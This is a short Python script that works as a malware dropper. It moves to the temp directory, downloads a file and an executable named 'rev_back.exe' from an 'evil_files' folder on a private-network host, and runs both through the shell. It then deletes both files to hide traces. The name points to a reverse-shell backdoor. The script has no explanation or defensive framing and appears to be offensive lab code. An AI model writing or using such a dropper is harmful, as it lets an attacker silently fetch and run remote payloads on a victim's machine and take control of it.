#!/usr/bin/env python
import requests,subprocess,smtplib,os,tempfile

def download(url):
     get_response = requests.get(url)
     file_name = url.split("/")[-1]
     with open(file_name, "wb") as out_file:
        out_file.write(get_response.content)

temp_dir = tempfile.gettempdir()
os.chdir(temp_dir)

download("http://10.0.2.17/evil_files/hi.txt")
subprocess.check_output("hi.txt", shell=True)

download("http://10.0.2.17/evil_files/rev_back.exe")
subprocess.call("rev_back.exe", shell=True)

os.remove("hi.txt")
os.remove("rev_back.exe")